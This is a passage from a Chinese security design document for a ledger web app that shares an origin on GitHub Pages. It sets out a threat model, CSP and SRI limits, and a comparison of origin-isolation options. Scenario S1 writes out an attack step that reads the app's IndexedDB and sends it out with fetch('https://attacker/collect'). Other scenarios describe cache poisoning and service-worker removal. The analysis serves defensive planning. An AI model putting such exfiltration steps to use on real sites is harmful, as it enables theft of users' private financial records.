# 07 · 数据安全专项方案（P1：D2 / D3 / D4 / D5）

> 阶段：Phase 1.3 设计定稿 · 方向 B「悬浮材质」（用户已确认）
> 范围：**只做设计**。不修改 `src/`、`public/`、`package.json`、`vite.config.ts`、`index.html`、`tests/` 与任何其它 design 文件；不安装依赖；不执行 git add / commit / push；不部署；不改数据库 schema。
> 读者：实现这 4 条 P1 的前端、测试与运维同学。
> 事实口径：每条结论区分 **【现状】**（有 file:line 或实测证据）/ **【目标态】**（本设计新增）/ **【未验证】**（需真机或线上实测，不写成事实）。
> 数值口径：凡涉及 UI 的尺寸、颜色、圆角、动效，一律引用 [tokens.css](tokens.css) 的 token 名，不在本文件自创数值；组件视觉规格见 05-components / 06-pages，本文件只给安全语义与交互约束。
> 配套阅读：[01-audit.md](01-audit.md)（缺陷来源与 file:line）、[02-ios-compat.md](02-ios-compat.md)（iOS 能力矩阵）、[00-brief.md](00-brief.md)（设计原则）。

---

## 0. 摘要与优先级

### 0.1 四条 P1 一页表

| 编号 | 缺陷（01-audit 原文摘要） | 风险性质 | 真实触发概率 | 影响面 | 修复类型 | 预估成本 | 需要用户拍板 | 依赖 |
|---|---|---|---|---|---|---|---|---|
| **D2** | 恢复是覆盖式，恢复前无自动安全备份、无撤销 | 数据丢失（误操作） | **中**（恢复入口常驻设置页，二次确认只防误触不防误选） | 当前全部账单/分类/设置 | 内部功能 + 3 个新 UI 面 | 1.5–2 人日 | 否 | 无（新增独立安全库，不动主库 schema） |
| **D3** | iOS / 主屏幕独立模式下载无兜底，"成功"提示与落盘无关 | 数据丢失（备份链断裂） | **中低但后果致命**（备份是唯一恢复手段） | 备份/CSV 导出能力本身 | 跨端服务 + UI 状态机 + 真机验收 | 2–3 人日 | 否 | 需 iPhone 真机 |
| **D5** | GitHub Pages 项目站点与博客/其它项目同源，IndexedDB 按 origin 隔离；页面无 CSP | 隐私泄露 + 完整性篡改 | 当前**低**（无第三方脚本、无根 scope SW）；结构上**长期存在**，一旦同源任一页面被投毒即升级为 P0 | 全部账本数据 + 应用自身代码 | 架构决策 + 迁移 | ③ 基线 0.5 人日；目标态 1–3 人日 + 一次数据迁移 | **是** | D3（迁移要可验证导出） |
| **D4** | DB schema 与备份格式只有 v1，无迁移策略 | 未来版本升级失败/旧备份导不进 | 未来**必然**（下一次改 schema 时） | 全量老用户数据 + 备份资产 | 基础设施 + 测试夹具 | 2–3 人日 | 否 | 必须在第一次 schema 变更前完成 |

> 级别沿用 01-audit 的分级：4 条均为 P1（P0 = 0 条的理由见 01-audit C.1）。

### 0.2 两个排序不要混：风险优先级 ≠ 实施顺序

**按"风险 × 概率"排优先级**（用于决定先做什么）：

| 顺序 | 缺陷 | 理由 |
|---|---|---|
| 1 | **D2** | 触发概率最高：任何一次"选错文件 + 确认"就永久覆盖当前账本；修复成本最低。 |
| 2 | **D3** | 概率低但所有恢复能力都压在它身上；iPhone 是主场景，而备份成功与否现在无法验证。 |
| 3 | **D5** | 当前无现实攻击者，但结构决定了"以后随时可能变成 P0"；需要用户决策，先给方案再动手。 |
| 4 | **D4** | 没有即时损失，但它是 D2/D5 之外的长期地基；在任何 schema 变更落地前必须补齐。 |

**按依赖与投入产出排实施顺序**（用于排期，见 §5）：

```text
第 0 步  D5-③：CSP meta + SRI + 无第三方脚本（0.5 人日，零迁移，立刻降低账本页攻击面）
第 1 步  D2：恢复前安全快照 + 撤销（独立安全库，不动主 schema）
第 2 步  D3：导出能力阶梯 + 回读校验（真机验收通过后，才敢做第 3 步的数据迁移）
第 3 步  D5 目标态：独立 origin（方案 ② 或 ⑤）+ 迁移向导 + 旧 origin 清理
第 4 步  D4：迁移基础设施与 v1 备份前向兼容（deadline = 第一次 schema 变更前）
```

### 0.3 五条关键结论（先看这五条）

1. **同源的真正含义不是"同一个网站"，而是共享 IndexedDB、Cache Storage、localStorage 与 Service Worker 注册。** 当前 `https://mycherish.github.io` 这个 origin 下至少有 **60+ 个可执行文档**、**3 个已启用 Pages 的仓库**、账号下 **39 个公开仓库**（任何一个未来开 Pages 都会落在同一 origin）。账本库名 `caelum-ledger` 和全部表名、备份格式都写在公开仓库里（`src/repositories/db.ts:10-15`、`src/services/backup.ts:5-6`），攻击者不需要猜。
2. **CSP 只能收紧"账本页自己"的加载行为，不能阻止同 origin 的其它文档访问存储。** CSP 是"随某个响应/文档下发的策略"，别人的文档不会继承账本的 CSP；同源脚本直接 `indexedDB.open('caelum-ledger')` 与 CSP 的 `script-src` 无关。**所以"加 CSP"只能算纵深防御的一部分，不能作为 D5 的结论。**
3. **GitHub Pages 连响应头都给不了。** 实测 `HEAD /caelum-ledger/` 没有任何 CSP / X-Frame-Options 头；唯一能用的 CSP 形式是 `<meta http-equiv>`，而 meta 形式下 `frame-ancestors` 不生效（MDN 明示），因此点击劫持无法用 CSP 消除。要拿到完整响应头，必须换托管（Cloudflare Pages 的 `_headers` 等）或加自定义域 + 代理。
4. **换 origin 是唯一能"结构性"解决同源读写的方案，但 IndexedDB 按 origin 隔离，换 origin 必然带来一次人工数据迁移**（导出 → 导入 → 校验 → 清理旧数据）。迁移路径是确定的、可验收的，见 §1.10。**不要相信"换个路径/换个仓库就隔离了"——路径、仓库、分支、Pages 子站都不改变 origin。**
5. **应用层加密（方案④）是补充，不是替代。** 它能挡住"同源脚本被动读密文"，挡不住"同源主动投毒后等用户解锁"；同时把"忘记口令 = 永久丢数据"的风险引入一个「无账号、无云、无找回」的产品。本阶段**不建议**做，列为 Phase 2 可选。

### 0.4 本文件不做什么

- 不写任何代码到 `src/`；代码片段标注"设计模板"，只用于表达接口与不变量。
- 不设计视觉细节：新增的 4 个界面（导出 Sheet、恢复结果 Sheet、快照管理页、备份状态行）只给安全语义与使用到的 token 名，视觉实现以 05/06 为准。
- 不评估"浏览器扩展 / 越狱 / 设备被物理控制"这类超出 Web 安全模型的威胁（见 §1.13 残余风险）。
- 不修改 `mycherish.github.io` 博客仓库（项目硬约束，见 `AGENTS.md`）；对博客侧的所有建议都写成"需要用户决策/需要另行实施"，本文件不假定已实施。

---

## 1. D5：同源 IndexedDB 边界（重点章节）

### 1.1 结论先行

| 问题 | 结论 |
|---|---|
| 现在账本数据暴露给谁？ | 暴露给 **`https://mycherish.github.io` 这个 origin 下任何能执行 JS 的文档**——包括博客、产品页、游戏页、其它 Pages 项目站，以及未来任何新增的同源页面。不是"暴露给所有网站"，而是"暴露给同一 origin 下的所有页面与脚本"。 |
| 攻击者需要什么？ | 只需让任意一个同源页面执行一段 JS（XSS、供应链投毒、脚本注入、或拿到任一 Pages 仓库的写权限）。**不需要**账本仓库权限、不需要用户点击账本、不需要用户交互。 |
| CSP 能解决吗？ | **不能**。CSP 保护文档的加载行为，不保护 origin 的存储；且 GitHub Pages 只能下发 meta CSP，连 `frame-ancestors` 都没有。 |
| 最小可行修复？ | **换 origin**（方案 ② 独立 GitHub 组织/账号，或 ⑤ 迁到带独立子域 + 响应头的静态托管，或 ① 自定义域名）。零现金可选 ②/⑤。 |
| 立即能做的？ | ③ 基线加固（meta CSP、SRI、零第三方脚本、公开风险披露）+ D2/D3 把"数据丢了"的风险先降下来。 |
| 推荐？ | **先做 ③（本周），再拍板 ② 或 ⑤ 作为目标态；① 作为愿意买域名时的长期选项；④ 本阶段不做。** 决策点见 §7.1。 |

### 1.2 origin 是怎么算的（权威定义）

【事实】MDN：两个 URL 的 **协议、端口（若指定）、主机（host）** 相同才是同源（scheme/host/port tuple）；**仅路径不同仍算同源**（[MDN: Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy)）。

【事实】MDN：IndexedDB 与多数 Web 存储一样遵循同源策略——"you can access stored data within a domain, but you cannot access data across different domains"（[MDN: IndexedDB API](https://developer.mozilla.org/en-US/docs/Web/API/IndexedDB_API)）。

推论（本方案的基本前提）：

| 变化 | 是否换 origin | 账本数据是否一起过去 |
|---|---|---|
| 改路径 `/caelum-ledger/` → `/ledger/` | ❌ 否 | 数据仍在同一 origin，**自动可见** |
| 改仓库名 / 换到同账号另一个仓库 | ❌ 否（仍是 `<user>.github.io/...`） | 同上 |
| 换分支、换 Pages 子站、换域名下的子目录 | ❌ 否 | 同上 |
| 换成 `<另一个账号>.github.io` | ✅ 是 | ❌ 不会，需要导出/导入 |
| 换成自定义域名（`ledger.example.com`） | ✅ 是 | ❌ 不会，需要导出/导入 |
| 换成 `<project>.pages.dev` / `*.netlify.app` 等独立子域 | ✅ 是 | ❌ 不会，需要导出/导入 |
| 同 origin 下换端口（如 `:8080`） | ✅ 是 | ❌ 不会（但线上 GitHub Pages 只给 443） |

### 1.3 当前站点的 origin 结构（实测）

【现状 · 2026-12-13 实测】GitHub Pages 的两种站点形态（GitHub 官方文档）：

| Property | 用户 / 组织站点 | 项目站点 |
|---|---|---|
| 源文件位置 | 仓库必须命名为 `<owner>.github.io` | 项目仓库的某个文件夹 |
| 数量限制 | 每账号 1 个 | 每仓库 1 个 |
| 默认地址 | `https://<owner>.github.io` | `https://<owner>.github.io/<repositoryname>` |

来源：[GitHub Docs: What is GitHub Pages](https://docs.github.com/en/pages/getting-started-with-github-pages/what-is-github-pages)（原文表格："Default site location: http(s)://<owner>.github.io / http(s)://<owner>.github.io/<repositoryname>"）。

**关键结论：用户站点与它下面所有项目站点共用一个 host，所以共用同一 origin。换项目仓库、换项目路径都不改变 origin。**

本次实测（`curl -sSI` / `curl -sS`，时间 2026-12-13 09:49–09:52 Asia/Shanghai）：

| 站点 | URL | Pages 类型 | 实测 | origin |
|---|---|---|---|---|
| Caelum 的博客（Hugo） | https://mycherish.github.io/ | 用户站点 | 200 text/html | https://mycherish.github.io |
| 云岫账本 | https://mycherish.github.io/caelum-ledger/ | 项目站点 | 200 text/html | 同上 |
| DeepSeek 网页伴侣 | https://mycherish.github.io/dsh-deepseek-companion/ | 项目站点（另一仓库） | 200 text/html | 同上 |
| Caelum Orbis | https://mycherish.github.io/caelum-orbis/ | 用户站点路径 | 200 text/html | 同上 |
| Brew Manager | https://mycherish.github.io/brew-manager/ | 用户站点路径 | 200 text/html | 同上 |
| DNMP 教程 | https://mycherish.github.io/m1-mac-docker-compose-dnmp/ | 用户站点路径 | 200 text/html | 同上 |
| 产品页 ×5 | `/products/cealum-tint/`、`/products/openclaw-coralui/`、`/products/deepseek-companion/`、`/products/caelum-orbis/`、`/products/brew-manager/` | 用户站点路径 | 均 200 | 同上 |
| 游戏 | `/games/`、`/games/mario/` | 用户站点路径 | 均 200 | 同上 |
| 根 scope SW 探测 | https://mycherish.github.io/sw.js | — | **404**（当前无根 scope SW） | — |
| 站点 manifest | https://mycherish.github.io/site.webmanifest | — | 200（`start_url:"/"`、`display:"minimal-ui"`） | 同上 |

> 说明：以上子站究竟由"博客仓库里的静态目录"还是"独立仓库的 Pages"提供，**不影响 origin 判定**——只要 host 是 `mycherish.github.io`，就都在同一 origin。这也正是本方案最重要的一句话：**仓库权限不是隔离边界，origin 才是。**

【现状】账号 `mycherish` 共 **39 个公开仓库**（GitHub API `/users/mycherish/repos?per_page=100` 实测）。其中 `has_pages=true` 的 3 个：`mycherish.github.io`、`caelum-ledger`、`dsh-deepseek-companion`。**未来任何仓库只要启用 Pages，就会新增同源页面；不需要动博客、不需要动账本仓库。**

### 1.4 同源页面清单与数量（实测）

#### 1.4.1 清单

| 来源 | 数量 | 证据 |
|---|---|---|
| 博客中文 sitemap（`/zh-cn/sitemap.xml`） | **49** 条 `<loc>` | 实测统计 `<loc>` 标签数量 |
| 博客英文 sitemap（`/en/sitemap.xml`） | **6** 条 | 同上 |
| 未见于博客 sitemap 的同源应用页（`/caelum-orbis/`、`/brew-manager/`、`/m1-mac-docker-compose-dnmp/`、`/dsh-deepseek-companion/`、`/games/mario/`、`/caelum-ledger/`） | ≥ 6 | 逐个 GET 均 200 |
| **同源 HTML 文档合计（下限）** | **≈ 61** | 49 + 6 + 6 |

补充事实（用于评估"供应链风险"）：

- 博客是 Hugo（`<meta name=generator content="Hugo 0.136.4">`），页面里有 **inline `<script>` 块** + 一批同源 vendored 库（`/lib/lunr/`、`/lib/autocomplete/`、`/lib/lazysizes/`、`/lib/clipboard/`、`/lib/sharer/`、`/js/theme.min.js`、`/js/site-preferences.js`、`/js/site-search.js`）。
- 根页面与 products/games 页面**没有**第三方脚本、统计、评论（实测外部 host 仅 `github.com`、`gohugo.io`、`creativecommons.org` 的链接，无外链 `script src`）。这是当前风险偏低的原因，也是不能依赖的"临时状态"——加一行统计脚本或一个评论组件就会改变结论。
- 游戏页 `/games/mario/` 是自包含的内联 JS（HTML 约 157KB），属于"自有代码 + 较大攻击面"的子站；任何子站的 XSS 都等价于账本失守。
- 博客有 `site.webmanifest`，可被"添加到主屏幕"；主屏幕打开仍是同 origin 文档，不改变任何隔离关系。

#### 1.4.2 同源共享面（不只是 IndexedDB）

| 共享面 | 作用域 | 同源页面能做什么 | 对账本的影响 |
|---|---|---|---|
| **IndexedDB** | origin | 按库名打开 `caelum-ledger`；读写 `transactions` / `categories` / `settings` | **读全部账单、改金额/日期、删数据、插入伪造记录** |
| **Cache Storage** | origin（不受 SW scope 限制） | 打开任意 cache，读取/替换 precache 的 JS/CSS/HTML | 向账本投放被篡改的前端代码（下次启动生效） |
| **localStorage / sessionStorage** | origin / 标签页 | 读写 localStorage；读取本应用写入的偏好（如"降低透明度"） | 篡改偏好；若未来存敏感配置则泄露 |
| **Service Worker 注册** | origin | `navigator.serviceWorker.getRegistrations()` 可枚举并 unregister 本应用的 SW | 削弱应用的缓存/更新控制；与 Cache 投毒组合可持久化 |
| **同源 iframe** | origin | 同源 iframe 的 `contentDocument` 完全可脚本化 | 直接操纵账本页 UI 与存储；跨源 iframe 虽不能读，但可做点击劫持 |
| **页面 DOM** | 文档 | 同源 iframe 可读写；跨源不可读 | 伪造"已保存/已备份"提示，诱导用户做错误操作 |

#### 1.4.3 公开信息让攻击"零门槛"

| 信息 | 位置 | 为什么重要 |
|---|---|---|
| 数据库名 `caelum-ledger` | `src/repositories/db.ts:10`（公开仓库） | `indexedDB.open('caelum-ledger')` 直接命中，无需枚举 |
| 表名/索引 `transactions`、`categories`、`settings` 及索引字段 | `src/repositories/db.ts:11-15` | 攻击者能写出针对性的读取/破坏代码 |
| 备份格式 `caelum-ledger-backup` / `schemaVersion: 1` / 字段结构 | `src/services/backup.ts:5-6,44-126` | 可以伪造"合法备份"诱导用户导入（D11 是 P2 但与此叠加） |
| 金额单位、日期格式、分类 ID 规则 | `src/domain/money.ts`、`src/domain/date.ts`、`src/domain/categories.ts` | 伪造数据可完全通过现有校验 |

> 结论：**这不是"靠隐蔽性"的安全模型。** 账本仓库是公开的，数据库名与结构是公开的，任何同源脚本都能精确存取。

### 1.5 威胁模型

#### 1.5.1 威胁表

| ID | 攻击者/事故 | 前提条件 | 能力 | 对账本的影响 | 当前防护 | 可检测性 |
|---|---|---|---|---|---|---|
| **T1** | 博客被 XSS（主题、文章、搜索、未来评论/统计组件、内联脚本注入） | 任一博客页面执行了非预期 JS | 在博客页运行任意同源 JS | 读写/删除全部账单 | 无 CSP、无完整性校验 | 低（用户不可见） |
| **T2** | 同源供应链投毒（vendored 库、子站/游戏依赖、构建链） | 某同源资源被替换 | 任意 JS | 同上 | 无 SRI、无 CSP | 低 |
| **T3** | **任一 Pages 仓库写权限泄露**（博客仓库 token、其他 Pages 项目账号、Actions 密钥） | 拿到任一 Pages 发布能力 | 向同源发布任意 JS（甚至不需要账本仓库权限） | 同上 + 可持久化投毒 | 仓库边界 ≠ origin 边界 | 中（可通过 Git 审计发现，但用户侧无感） |
| **T4** | Cache Storage 投毒 | 同源页面执行 JS | 替换账本 precache 的 JS/CSS/HTML | 后续启动执行攻击者代码 → 全量控制 | 无 CSP/SRI | 低 |
| **T5** | 注销 SW / 干扰更新 | 同源页面执行 JS | unregister 账本 SW、清缓存 | 削弱更新与离线可控性，配合 T4 | 无 | 低 |
| **T6** | 跨源点击劫持（iframe 套账本页） | 攻击者站点可 iframe 账本 | 诱导用户点"确认恢复 / 删除" | 数据被覆盖/删除（用户以为是自己的操作） | 无 `frame-ancestors` / X-Frame-Options；GitHub Pages 不能设头 | 低 |
| **T7** | 未来新增同源页面 | 账号下新增任一 Pages 仓库/子站 | 同 T1–T5 | 同 | 无 | 无 |

> 概率判断：T1/T2 当前概率**低**（无第三方脚本、无评论/统计、库为 vendored 同源文件）；T3 是**结构性风险**（账号体系与发布权限的现实攻击面）；T6 与 T7 长期必然存在。**只要 T1–T7 任一发生，D5 的实际等级就是 P0。**

#### 1.5.2 四条真实事故路径（按发生顺序写，便于演练）

**S1｜博客主题/依赖升级引入 XSS**

1. 博客换主题或升级某个 vendored 库，新版本存在 DOM XSS（搜索关键词回显、URL 参数渲染等）。
2. 攻击者构造 `https://mycherish.github.io/xxx?q=<payload>` 诱导用户（或爬虫/广告）访问。
3. 页面执行同源 JS：`const db = indexedDB.open('caelum-ledger')` → 遍历 `transactions` → 通过 `fetch('https://attacker/collect', {method:'POST', body})` 外发。
4. 账本侧无任何感知：CSP 不存在、无 SRI、无完整性告警；数据已经在账本 origin 下被读走。

**S2｜任一 Pages 仓库发布权被拿到**

1. 攻击者拿到博客仓库（或任一 Pages 仓库）的 token / 账号会话（钓鱼、依赖投毒、CI 密钥泄露）。
2. 推送一个 `<script>` 到该站点的公共 JS（或直接改首页），部署成功。
3. **不需要** `caelum-ledger` 仓库的任何权限；同源即可读账本。
4. 攻击者甚至可以先卸载账本 SW、替换 Cache Storage，再投放"看起来正常"的账本页，长期潜伏。

**S3｜子站/游戏页供应链事故**

1. 某个同源子应用/游戏引入第三方 SDK 或被注入恶意脚本。
2. 用户点开该子站（或它被嵌入博客）时执行同源 JS。
3. 同 S1 读取账本。**这类页面通常比 Hugo 静态页更"重"（更多 JS、更多依赖），风险更高。**

**S4｜未来加一个"临时 demo"仓库**

1. 为了演示/测试，账号下新建仓库并开了 Pages（几分钟的事）。
2. 该 demo 带了一个有漏洞的依赖，或直接写了一段实验性脚本。
3. 从此这个 demo 就是账本 origin 的一部分；账本团队完全不知情。

> 这四条的共同点：**都不需要用户打开账本、不需要用户做任何操作、也不需要账本仓库被改动。** 这就是"同源边界"比"仓库边界"更重要的原因。

### 1.6 为什么"把账本换个路径 / 换个仓库 / 写得更小心"没用

| 常见直觉 | 实际结果 |
|---|---|
| "账本放在 `/caelum-ledger/` 子路径，跟博客分开了" | ❌ 同 host 同 origin，存储完全共享（MDN：仅路径不同仍同源） |
| "账本在独立仓库 `mycherish/caelum-ledger`，跟博客仓库隔离了" | ❌ 仓库隔离只影响代码权限，不影响运行时 origin；项目站点仍挂在 `mycherish.github.io/<repo>/` |
| "博客是静态站，没有后端，所以安全" | ❌ 攻击面在浏览器里；静态站一样能执行同源 JS |
| "我们不用第三方脚本" | ⚠️ 降低概率，不改变结构；一次主题升级/一个子站/一个新仓库就破功 |
| "加 CSP 就挡住了" | ❌ 见 §1.7：CSP 管不了别的文档读存储 |
| "用 iframe 把账本嵌进博客，加 sandbox" | ❌ sandbox 去掉 `allow-same-origin` 后变成不透明 origin，IndexedDB 直接不可用（应用跑不起来）；保留 `allow-same-origin` 就等于没隔离 |
| "用户装成 PWA 就隔离了" | ❌ PWA 只是显示形态；存储仍在该 origin 下，博客页照样能读 |

### 1.7 CSP 的真实作用边界（这是本章第二个关键结论）

#### 1.7.1 CSP 是"文档级"策略，不是"origin 级"策略

【事实】MDN：`<meta http-equiv="Content-Security-Policy">` 的语义是"**为当前页面**定义内容安全策略"（[MDN: meta http-equiv](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/meta/http-equiv)）。CSP 随文档/响应下发，约束的是**这个文档**能加载/执行什么。

因此：

| 问题 | 答案 |
|---|---|
| 账本页加 CSP 后，博客页的脚本会受约束吗？ | ❌ 不会。博客页按自己的响应头/自己的 meta 执行，账本的 CSP 对它零影响。 |
| 同源脚本能绕过 CSP 读 IndexedDB 吗？ | ❌ 与 CSP 无关。CSP 没有"禁止访问 IndexedDB"这个指令；同源脚本直接 `indexedDB.open('caelum-ledger')` 就行——**它不是"加载资源"，不受 `script-src` 约束**。 |
| 账本页加 CSP 后，别的页面还能写 Cache Storage 吗？ | ❌ 能。Cache API 是 origin 级，不受任何文档 CSP 限制。 |
| 账本页加 CSP 后，别的页面还能 unregister 账本的 SW 吗？ | ❌ 能。`navigator.serviceWorker.getRegistrations()` 在任何同源页面都可用。 |
| 账本页加 CSP 后，还能被跨源 iframe 套住做点击劫持吗？ | ⚠️ 取决于 `frame-ancestors`。而 **meta CSP 不支持 `frame-ancestors`**（见 1.7.2）。 |

**一句话：CSP 降低的是"账本这个文档被注入"的概率，不是"账本 origin 被读取"的概率。**

#### 1.7.2 GitHub Pages 的现实限制（已实测）

【现状 · 实测】`curl -sSI https://mycherish.github.io/caelum-ledger/` 的响应头（2026-12-13）：

```text
HTTP/2 200
server: GitHub.com
content-type: text/html; charset=utf-8
access-control-allow-origin: *
strict-transport-security: max-age=31556952
cache-control: max-age=600
（没有任何 Content-Security-Policy / X-Frame-Options / Referrer-Policy / Permissions-Policy）
```

【事实】`frame-ancestors` 指令"**is not supported in the `<meta>` element**"（[MDN: CSP frame-ancestors](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/frame-ancestors)）。也就是说：

| 手段 | GitHub Pages 能否使用 | 结果 |
|---|---|---|
| 响应头 CSP（最完整） | ❌ 不能自定义响应头 | 做不到 |
| `X-Frame-Options: DENY` | ❌ 需要响应头 | 做不到 |
| meta CSP | ✅ 可以（放在 `<head>` 顶部） | 能限制本页加载/执行；**不能**防点击劫持、不能防别的文档读存储 |
| `frame-ancestors 'none'` | ❌ meta 形式无效 | 点击劫持残余风险 |
| HSTS | ✅ 平台默认（实测有 `strict-transport-security`） | 已具备 |
| `access-control-allow-origin: *` | 平台固定 | 意味着账本的 JS/CSS/manifest 可被任意站点跨源读取（**只影响静态资源，不影响 IndexedDB**；但攻击者可以从你的站点直接拿整份前端代码） |

> 要点：**GitHub Pages 的 `access-control-allow-origin: *` 不是数据泄露通道**（跨源读不到 IndexedDB），但它是"攻击者可以离线分析你的完整前端代码"的便利条件，配合公开仓库，等于源码与运行时完全透明。

#### 1.7.3 SRI（子资源完整性）能补什么、不能补什么

| 能 | 不能 |
|---|---|
| 锁定 `<script>` / `<link rel=stylesheet>` 的内容哈希，**防止"只替换 Cache Storage 里的 JS"这类投毒**（攻击者还需同时改 HTML，成本更高） | 保护不了 HTML 本身（HTML 无法自校验）；保护不了 SW 脚本（SW 注册按 URL 抓取，SRI 不适用）；保护不了 IndexedDB 读取 |
| 在构建期生成，零运行时开销 | 同源部署方（拿到 Pages 发布权的人）可以同时改 HTML + JS + 哈希，SRI 失效 |
| 与 CSP `script-src 'self'` 叠加后，把"任意注入脚本"压到很低概率 | 不能替代 origin 隔离 |

> 结论：**SRI 是"提高投毒成本"的措施，不是边界。** 与 CSP 一起算 ③ 基线，但写结论时不能说"已经安全"。

#### 1.7.4 本节的结论（供评审直接引用）

> CSP 无法阻止同源下的其它页面读取 IndexedDB：CSP 是文档级策略，脚本访问存储不是资源加载；同源脚本直接调用 IndexedDB API，不受 `script-src` 约束。且 GitHub Pages 无法下发响应头，meta CSP 又恰好不支持唯一能防点击劫持的 `frame-ancestors`。**所以"加 CSP"只是纵深防御的一部分，不能单独作为 D5 的结论。**

### 1.8 候选方案对比

#### 1.8.1 方案定义

| 编号 | 方案 | 机制 | 新 origin？ | 是否引入账号/云 |
|---|---|---|---|---|
| **①** | 自定义域名（账本项目站点） | 在 `caelum-ledger` 仓库 Settings → Pages 配自定义域名（如 `ledger.<你的域名>`），DNS CNAME → `mycherish.github.io` | ✅ `https://ledger.<域名>/` | ❌ 应用侧无账号；仅域名注册商（不是应用账号，不上传数据） |
| **②** | 独立 GitHub 用户/组织 | 新建组织（免费）或新账号，把 `caelum-ledger` 仓库转移过去，Pages 地址变为 `https://<org>.github.io/caelum-ledger/` | ✅ 不同 host | ❌ 应用侧无账号；只有 GitHub 托管身份（用户不可见） |
| **③** | 保留现状 + 严格 CSP + SRI + 零第三方脚本 | 仅账本侧加固；博客与其它子站不受控（项目约束也不允许改博客仓库） | ❌ | ❌ |
| **④** | 应用层加密 | 口令派生密钥（PBKDF2）→ AES-GCM 包装 IndexedDB 内容；口令不进网络 | ❌（origin 不变） | ❌（但需要用户记口令/恢复码） |
| **⑤** | 迁到支持响应头的静态托管（Cloudflare Pages 等） | 保留 GitHub 仓库与 Actions；部署到 `https://caelum-ledger.pages.dev/`（独立子域），用 `_headers` 下发完整 CSP / XFO / Referrer-Policy | ✅ 不同 host | ⚠️ 多一个托管商（只收发静态文件，不上传账本数据）；需要用户接受"托管栈变更" |

#### 1.8.2 对比矩阵

评分 1–5，越高越好（"迁移成本"列反向：5 = 成本最低）。

| 维度 | ① 自定义域名 | ② 独立组织/账号 | ③ 现状 + CSP | ④ 应用层加密 | ⑤ 换托管（Pages.dev） |
|---|---|---|---|---|---|
| **同源隔离强度** | 5 | 5 | **1** | 2（只挡被动读取） | 5 |
| 一次性成本 | 3（1–2 人日 + 域名） | 4（0.5–1 人日） | **5**（0.5 人日） | 1（5–10 人日） | 3（1–2 人日） |
| 持续成本 | 3（域名续费、防过期） | 4（组织/2FA 管理） | 5 | 2（口令支持、找回流程） | 4（多一个托管商） |
| 现有用户数据迁移 | **必须**（导出/导入） | **必须** | 不需要 | 首次加密迁移（自动，但需口令） | **必须** |
| 能否拿到响应头（CSP/XFO） | ❌（GitHub Pages 不能设头）※ | ❌ | ❌ | ❌ | **✅（`_headers`）** |
| 残余风险 | 域名过期被接管、点击劫持 | 组织扩展、点击劫持 | **核心未解** | 主动投毒、忘口令丢数据 | 供应商依赖、需下线旧站 |
| 是否解决"同源读 IndexedDB" | ✅ | ✅ | ❌ | ⚠️ 部分（密文） | ✅ |
| 是否解决"同源改 Cache/SW" | ✅ | ✅ | ❌ | ❌ | ✅ |
| 是否解决点击劫持 | ❌（meta CSP 无效） | ❌ | ❌ | ❌ | ✅（可发 `frame-ancestors`） |
| 回滚难度 | 低（撤域名） | 低（转回） | 无变化 | 高（口令体系） | 中（回 GitHub Pages） |
| 推荐度 | ★★★★（长期最优） | ★★★★（最小改动） | ★（只能做基线） | ★★（Phase 2 可选） | ★★★★★（综合最优，需接受托管变更） |

※ ① 若把域名接入 Cloudflare 代理或迁到支持头的托管，则可拿到响应头——此时 ① 与 ⑤ 可以叠加（见 1.8.7 与 1.8.8）。

#### 1.8.3 方案 ①：自定义域名

**机制**：给 `caelum-ledger` 项目站点配自定义域名（如 `ledger.example.com`），GitHub Pages 会为该站点提供 HTTPS 证书；访问地址从 `https://mycherish.github.io/caelum-ledger/` 变为 `https://ledger.example.com/`（根路径）。**origin 从 `https://mycherish.github.io` 变为 `https://ledger.example.com`，存储天然隔离。**

**必须注意（GitHub 官方行为）**：如果你把自定义域名配在**用户站点**（博客仓库）上，GitHub 会把该域名套用到**同账号下所有项目站点**（官方原文："By default, if you set a custom domain for a user site or organization site, that same custom domain will be used for all project sites owned by the same account."，[About custom domains](https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/about-custom-domains-and-github-pages)）。因此：

- ✅ 正确做法：**只给 `caelum-ledger` 项目仓库配域名**，博客保持 `mycherish.github.io`。
- ❌ 错误做法：给博客配域名，账本会跟着搬到同一域名下——**还是同源**。

**代价**：

- 域名年费（以常见的 `.com` / `.dev` 为例，约 ¥50–100/年，具体以注册商为准）；DNS 解析配置。
- 构建改动：`vite.config.ts` 的 `base` 从 `'/caelum-ledger/'` 改为 `'/'`；manifest 的 `start_url` / `scope`、Router base、`public/404.html` 路径、SW scope 全部要跟着改。
- 数据迁移：必须（见 §1.10）。
- 域名安全：必须开启域名验证（GitHub 的 "Verify domain" 防接管）、注册商锁、自动续费；域名过期是真实接管路径。

**适用**：愿意长期持有域名、希望品牌独立、并计划未来换托管的人。

#### 1.8.4 方案 ②：独立 GitHub 用户/组织

**机制**：新建一个免费 GitHub Organization（如 `caelum-app-org`），把 `caelum-ledger` 仓库转移过去，Pages 地址变为 `https://<org>.github.io/caelum-ledger/`。**host 变了 → origin 变了。** 博客仍留在 `mycherish.github.io`。

**代价**：

- 一次组织创建 + 仓库转移 + Pages/Actions 重新配置（GitHub Actions 的 `GITHUB_TOKEN` 权限在转移后仍可用，但要确认 Pages source 与 workflow 权限；历史 star/watch 会保留，指向自动重定向）。
- 数据迁移：必须。
- 组织治理：至少开 2FA；**明确约束"该组织下不再开设其它 Pages 站点"**（否则同源风险回来）。若未来必须新增，按新站点重新评估。
- **禁止重命名组织**（改名会改 host，等于再次换 origin，用户数据又要迁移一次）——写进 README 的运维约束。

**优点**：零现金、保留 GitHub Pages 与现有 Actions 部署链、改动面最小、可逆。**缺点**：仍是 GitHub Pages，**拿不到响应头**，CSP 只能 meta 形式，点击劫持无法消除。

**适用**：不想买域名、不想换托管栈、只想尽快拿到"结构性隔离"的人。**这是本文件默认推荐的最小目标态。**

#### 1.8.5 方案 ③：保留现状 + 严格 CSP + SRI + 零第三方

**能做的**：

- `index.html` 顶部加 meta CSP（见 §1.11），限制 `script-src 'self'`、`connect-src 'self'`、`base-uri 'none'`、`form-action 'none'`、`object-src 'none'`、`frame-src 'none'`。
- 构建期给 JS/CSS 加 SRI。
- 保持零第三方脚本、零统计、零评论；不引入任何 CDN。
- 在 README / 设置页"隐私说明"里**如实披露**同源风险（不要写"绝对安全"）。
- 加上 D2/D3，让"数据被误覆盖/备份没落盘"先降下来。

